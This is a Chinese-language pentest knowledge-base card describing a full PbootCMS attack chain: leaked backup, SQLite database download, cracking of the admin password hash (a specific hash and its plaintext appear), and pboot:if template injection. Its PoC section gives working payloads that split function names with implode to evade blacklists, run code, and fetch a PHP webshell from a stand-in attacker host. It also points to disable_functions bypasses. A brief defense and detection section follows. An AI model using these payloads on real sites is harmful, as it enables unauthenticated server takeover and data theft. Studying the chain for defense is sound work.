---
id: web-php-rce-pbootcms-backup-sqlite-admin-template-rce
title: PbootCMS 备份 config.tar.gz 泄露 → SQLite 拖库破解后台口令 → 模板标签动态函数拼写 RCE
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-backup-sqlite-admin-template-rce
tags:
- web
- php
- pbootcms
- backup-leak
- sqlite
- md5
- admin-takeover
- template-injection
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V877
  verified_at: '2026-11-16T22:52:12+08:00'
  notes: 已对照原文与 61 张本地图核对：xray 扫出 config.tar.gz（图 07/08）、database.php 中 type=sqlite、dbname=/data/c6613b090db86e60916afb3af6f923d2.db（图 10）、直接下载 41.5KB 的 db（图 12）、ay_user 表 admin 密码 8187bef2c0b83e6b0b747d92b0a65eb1 经 md5(md5()) 破解为 admin7788（图 14/15）、后台 V2.0.8-20200426（图 16）、站点描述中 pboot:if+implode 拆函数名打 phpinfo（图 17/18）与远程 file_put_contents 落地 test.php（图 19/20），链条一致。修正步骤 1 的 type=sqLite 笔误为 sqlite。dedup 候选（PbootCMS iflabel 动态函数 WAF/RASP 绕过卡、后台站点信息 copy 写马卡、SQLite+MD5+SSH 复用卡）均为链中某一环，本卡为无凭据入口的完整链，非同一条，保留。原文仅后台显示目标版本 V2.0.8，未标注受影响区间，不设 affected_versions。未验证点：正文另有 4 个 xzfile 外链图未在本地 img 清单，未读取；未实机复现。
url: /docs/web/php/rce/web-php-rce-pbootcms-backup-sqlite-admin-template-rce/
draft: false
kb_aliases:
- PbootCMS 备份泄露拿后台
- PbootCMS SQLite 拖库破解管理员
- PbootCMS 模板 RCE 完整链
- pboot:if implode 函数拼接
---

## 一句话结论

当 PbootCMS 站点遗留可下载的 `config.tar.gz` 备份、且 SQLite 数据库文件位于 Web 可访问的 `/data/` 下时，攻击者可从备份的 `database.php` 得到 db 文件名并直接拖库，破解后台口令哈希 `md5(md5(password))` 登录后台，再在模板/站点信息中写入 `pboot:if` 表达式，用 `implode` 把危险函数名拆成数组拼回字符串执行，最终写成 WebShell。

## 原理

- PbootCMS 默认使用 SQLite，`config/database.php` 返回 `'type' => 'sqlite'`、`'dbname' => '/data/<hash>.db'`；数据库文件放在站点 Web 根的可访问路径下，若服务器未禁止 `.db` 直链即可被下载。`ay_user` 表保存后台账号，`password` 为 `md5(md5(明文))`，无盐、固定 32 位十六进制，可离线字典或在线站点破解。
- `config.tar.gz` 是运维/迁移常遗留的整站配置备份，解包后包含 `database.php` 与 `config.php`，直接暴露数据库类型与 db 文件路径；配合目录扫描（dirb/xray 的 backup 规则）即可发现。
- 登录后台后，模板/站点信息等字段会进入 `pboot:if` 标签解析，解析器把条件表达式拼进 `eval('if(...)')`。表达式里的函数名可用 `implode('', ['c','a','l','l','_','u','s','e','r','_','f','u','n','c'])` 这类数组拆分再拼接的方式动态构造，从而绕过对 `system`/`eval`/`file_put_contents` 等关键字与函数名的黑名单过滤。
- 因此整条链为：备份泄露 → 得到 db 路径并拖库 → 破解管理员口令 → 后台模板注入 → 动态函数名执行代码/远程下载 WebShell；每一环本身都是常见缺陷，组合后不需要任何前置凭据即可从外网拿到服务器权限。

## 触发条件

- 站点根或可枚举目录下存在可下载的 `config.tar.gz` 等整站/配置备份；
- SQLite `.db` 文件位于 Web 可访问路径（如 `/data/`）且服务器未拦截 `.db` 下载；
- 管理员口令的 `md5(md5())` 可被字典/在线破解命中（弱口令或常见口令）；
- 攻击者能以管理员进入后台并编辑模板/站点信息，`pboot:if` 标签解析可用。

## 利用步骤

1. 目录扫描/被动扫描发现备份：`GET /config.tar.gz` 下载并解包，读取 `config/database.php`，得到 `type=sqlite` 与 `dbname=/data/<hash>.db`。
2. 直接下载数据库：`GET /data/<hash>.db`，用 DB Browser for SQLite 打开，浏览 `ay_user` 表取 `admin` 的 `password`。
3. 破解 `md5(md5(明文))`：先按双层 MD5 生成字典，或利用在线 MD5 站点直接查询；得到明文后在 `/admin.php` 登录。
4. 在后台「站点信息」或模板编辑处写入 `pboot:if` 表达式验证执行（如输出 `phpinfo`），再写入远程下载/落地 WebShell 的表达式。
5. 访问生成的 `test.php` 等文件连接 WebShell；若 `disable_functions` 禁用大量命令函数，改用 PHP7 backtrace UAF 等绕过手段继续执行系统命令。

## PoC

```text
# 1) 备份泄露 -> 数据库路径
GET /config.tar.gz
# database.php 片段：
#   'type' => 'sqlite',
#   'dbname' => '/data/c6613b090db86e60916afb3af6f923d2.db',
GET /data/c6613b090db86e60916afb3af6f923d2.db
# ay_user.password = 8187bef2c0b83e6b0b747d92b0a65eb1  -> 破解得 admin7788

# 2) 后台模板/站点信息写入表达式，先打 phpinfo
{pboot:if(implode('', ['c','a','l','l','_','u','s','e','r','_','f','u','n','c'])(implode('',['p','h','p','i','n','f','o'])))}!!!{/pboot:if}

# 3) 远程读取 2.txt 并落地 test.php（2.php 内容为 <?php eval($_POST[pass]);?>）
{pboot:if(implode('',['f','i','l','e','_','p','u'.'t','_','c','o','n','t','e','n','t','s'])(implode('',['2','.php']),
implode('',['<?php file_','put_','contents(','"test.php",','file','_get_','contents("','http://attacker:8000/2.txt','"))?>'])))}!!!{/pboot:if}
```

## 变体与关联

- 关联：[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]（`pboot:if` 表达式动态函数名绕过 WAF/RASP，本卡补充无凭据入口与前序拖库）；[[web-php-rce-pbootcms-backend-siteinfo-copy-webshell]]（已知后台口令后站点信息写马）；[[pentest-lateral-movement-web-sqlite-db-md5-ssh-reuse]]（SQLite 拖库 + MD5 破解 + 凭据复用，本卡为 PbootCMS 具体落地链）。
- 变体：db 文件不可直链时可用 LFI/目录穿越读取；口令哈希若为单层 MD5 或带固定盐，破解/重算方式相应调整；备份文件名可换成 `www.tar.gz`、`backup.zip` 等。
- 边界：`.db`/`.tar.gz` 被服务器规则拒绝、口令为强随机且后台有验证码/双因素时，链条中断。

## 检测与防御

- 防御：备份文件与 SQLite 数据库移出 Web 根；Nginx/Apache 明确拒绝 `.db`、`.tar.gz`、`.zip` 等静态下载；后台口令改用 `password_hash` 加盐存储并强制强口令，后台限制来源 IP。
- 防御：`pboot:if` 模板表达式对可用函数做白名单，禁用 `implode`/`call_user_func`/`file_put_contents` 等敏感函数组合；模板与站点信息修改需二次审核。
- 检测：短时间下载大体积 `.db`/`.tar.gz`；后台登录爆破与异常 IP 登录；模板内容出现嵌套 `pboot:if` 与函数名数组拼接；Web 目录新增 PHP 文件与对外 HTTP 下载行为。
